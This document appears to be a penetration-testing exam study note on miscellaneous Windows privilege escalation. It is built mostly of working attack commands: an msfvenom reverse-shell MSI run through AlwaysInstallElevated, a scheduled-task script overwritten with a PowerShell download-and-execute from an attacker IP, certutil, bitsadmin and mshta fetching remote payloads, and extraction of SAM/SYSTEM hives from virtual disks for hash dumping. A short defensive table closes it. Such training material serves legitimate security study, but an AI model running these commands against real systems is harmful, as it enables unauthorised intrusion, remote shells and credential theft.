# 🎲 18_Miscellaneous
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** Standard misconfigurations (services, unquoted paths, tokens) are patched or absent.
>
> **FLOW:** ENUMERATE POLICIES/TASKS/FILES → IDENTIFY MISCONFIGURATION → EXECUTE LOLBAS/MSI/TASK HIJACK → VERIFY SYSTEM
>
> **PRIMARY CHECKS:** `AlwaysInstallElevated`, `schtasks`, `accesschk`, `Get-LocalUser`, `certutil`
>
> **GOAL:** Leverage overlooked OS features, Group Policies, scheduled tasks, or hidden file artifacts to escalate privileges.

---

## 🎯 OBJECTIVE

Exploit non-standard privilege escalation vectors. This includes abusing trusted Microsoft binaries (LOLBAS), misconfigured installer policies, vulnerable legacy components, weak scheduled task permissions, and sensitive data hidden in virtual disks or user description fields.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# WinPEAS (Flags AlwaysInstallElevated, interesting files, tasks)
.\winPEAS.exe quiet cmd

# Snaffler (Comprehensive file hunting for passwords/keys/VHDs)
.\Snaffler.exe -s -o snaffler.log
```

## Manual

### Policy & Task Enumeration

```cmd
# Check AlwaysInstallElevated (Both must be 0x1)
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# List non-Microsoft scheduled tasks
schtasks /query /fo LIST /v | findstr /i "TaskName" | findstr /v "Microsoft"

# Check local user descriptions for passwords
Get-LocalUser | Select Name, Enabled, Description
```

> [!CHECK]  
> **Look for:**
> - `AlwaysInstallElevated` set to `0x1`.
> - Writable directories containing scheduled task scripts (`C:\Scripts\`).
> - Virtual disk files (`.vhd`, `.vhdx`, `.vmdk`) in backup or dev directories.
> - Plaintext passwords in user/computer descriptions.

---

# 🧭 02 — DECISION TREE

```text
                     STANDARD PRIVESC FAILED
                          │
                          ▼
                 Check AlwaysInstallElevated?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Generate MSI    Check Scheduled Tasks
              (msfvenom)      (accesschk on script dirs)
                    │           │
                    ▼           ▼
              msiexec /quiet  Modify Script & Wait/Trigger
                    │           │
                   YES         FAIL
                    │           │
                    ▼           ▼
              SYSTEM Shell    Check User Descriptions
                              (Get-LocalUser)
                                    │
                                   YES
                                    │
                                    ▼
                              Use Creds for RunAs / SSH
                                    │
                                   FAIL
                                    │
                                    ▼
                              Hunt Virtual Disks (.vhd/.vhdx)
                                    │
                                    ▼
                              Mount & Extract SAM/SYSTEM
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — AlwaysInstallElevated

> [!WHEN]  
> Both HKLM and HKCU registry keys for `AlwaysInstallElevated` are set to `1`.

### EXPLOIT
```bash
# 1. Generate malicious MSI on attack machine
msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.5.200 LPORT=4444 -f msi > exploit.msi

# 2. Transfer to target and execute silently
msiexec /i C:\temp\exploit.msi /quiet /qn /norestart
```
> [!SUCCESS]  
> The MSI installs with `NT AUTHORITY\SYSTEM` privileges, triggering the reverse shell.

---

## Attack Vector 2 — Scheduled Task Hijacking

> [!WHEN]  
> A scheduled task runs a script/binary in a directory where you have write permissions.

### CHECK
```cmd
# Find writable task script directories
accesschk.exe /accepteula -s -d C:\Scripts\
# Look for: RW BUILTIN\Users
```

### EXPLOIT
```powershell
# Append or overwrite the script executed by the task
echo "powershell -c IEX(New-Object Net.WebClient).DownloadString('http://172.16.5.200/shell.ps1')" > C:\Scripts\backup.ps1

# Wait for the task to trigger, or trigger it manually if permitted:
schtasks /run /tn "BackupTask"
```

---

## Attack Vector 3 — LOLBAS (Living Off The Land)

> [!WHEN]  
> Traditional download tools (wget, curl, powershell) are blocked by AppLocker/AV.

### EXPLOIT
```cmd
# Certutil (Download)
certutil.exe -urlcache -split -f http://172.16.5.200/payload.exe payload.exe

# Bitsadmin (Download)
bitsadmin /transfer myJob http://172.16.5.200/payload.exe C:\temp\payload.exe

# Mshta (Execute remote HTA)
mshta http://172.16.5.200/malicious.hta
```

---

## Attack Vector 4 — Virtual Disk Mounting & Hash Extraction

> [!WHEN]  
> You find `.vhd`, `.vhdx`, or `.vmdk` files (e.g., in backup shares).

### EXPLOIT (Windows)
```powershell
# Mount the virtual disk
Mount-VHD -Path "C:\backups\server.vhdx"

# Note the assigned drive letter (e.g., E:)
# Extract hives from the mounted drive
copy E:\Windows\System32\config\SAM C:\temp\
copy E:\Windows\System32\config\SYSTEM C:\temp\
```

### EXPLOIT (Linux)
```bash
# Mount read-only using libguestfs
guestmount --add server.vhdx --ro /mnt/vhd/ -m /dev/sda1
cp /mnt/vhd/Windows/System32/config/SAM .
cp /mnt/vhd/Windows/System32/config/SYSTEM .
```

### NEXT
```bash
# Dump hashes locally
secretsdump.py -sam SAM -system SYSTEM LOCAL
```

---

## Attack Vector 5 — Description Field Harvesting

> [!WHEN]  
> Admins lazily store credentials in account descriptions.

### EXPLOIT
```powershell
# Local accounts
Get-LocalUser | Select Name, Description

# Domain accounts (if domain-joined)
net user forend /domain
Get-ADUser -Identity forend -Properties Description
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify privilege level
whoami
whoami /priv

# Verify mounted drives (if VHD)
Get-Volume
```

> [!SUCCESS]  
> You have achieved `SYSTEM`, extracted valid hashes, or found cleartext credentials.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Miscellaneous techniques often leave obvious artifacts (MSI installs, modified scripts, mounted drives).

### Action
```cmd
# Unmount virtual disks
Dismount-VHD -Path "C:\backups\server.vhdx"

# Restore modified scheduled task scripts
# (Keep a backup before overwriting)

# Delete dropped LOLBAS payloads
del C:\temp\payload.exe
del C:\temp\exploit.msi
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
MISCELLANEOUS PRIVESC
│
├── Policy: AlwaysInstallElevated → msfvenom MSI → msiexec
├── Tasks: Writable Script Dir → Overwrite → Wait/Trigger
├── LOLBAS: Certutil/Bitsadmin → Bypass AV/AppLocker
├── Artifacts: User Descriptions → Cleartext Passwords
└── Files: Virtual Disks (.vhd) → Mount → Extract SAM/SYSTEM
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check AIE Policy|`reg query HKLM\...\Installer /v AlwaysInstallElevated`|
|Generate MSI|`msfvenom -p windows/x64/shell_reverse_tcp ... -f msi`|
|Install MSI|`msiexec /i exploit.msi /quiet /qn /norestart`|
|List Tasks|`schtasks /query /fo LIST /v`|
|Check Task Dir Perms|`accesschk.exe -s -d C:\Scripts\`|
|LOLBAS Download|`certutil -urlcache -split -f <URL> <FILE>`|
|Mount VHD (Win)|`Mount-VHD -Path "file.vhdx"`|
|Check Descriptions|`Get-LocalUser \| Select Name, Description`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|AlwaysInstallElevated|MSI execution by non-admin (Event 4688)|Disable policy via GPO; AppLocker|
|Task Hijacking|File modification in task dirs (Event 4663)|Restrict write access to script directories|
|LOLBAS Abuse|Execution of certutil/bitsadmin for network I/O|Block unnecessary LOLBAS via WDAC/AppLocker|
|VHD Mounting|Event 4663 on .vhdx files; new volume creation|Restrict access to backup shares; Monitor mount events|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The edge cases are often the only cases left.** When the front door is locked, check the windows (LOLBAS), the basement (Scheduled Tasks), and the trash (Virtual Disks/Descriptions). Misconfigurations in policies like `AlwaysInstallElevated` are a guaranteed path to SYSTEM.

> [!TLDR]  
> **1. Check Policies → 2. Hunt Tasks/Files → 3. Abuse LOLBAS → 4. Mount/Extract → 5. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

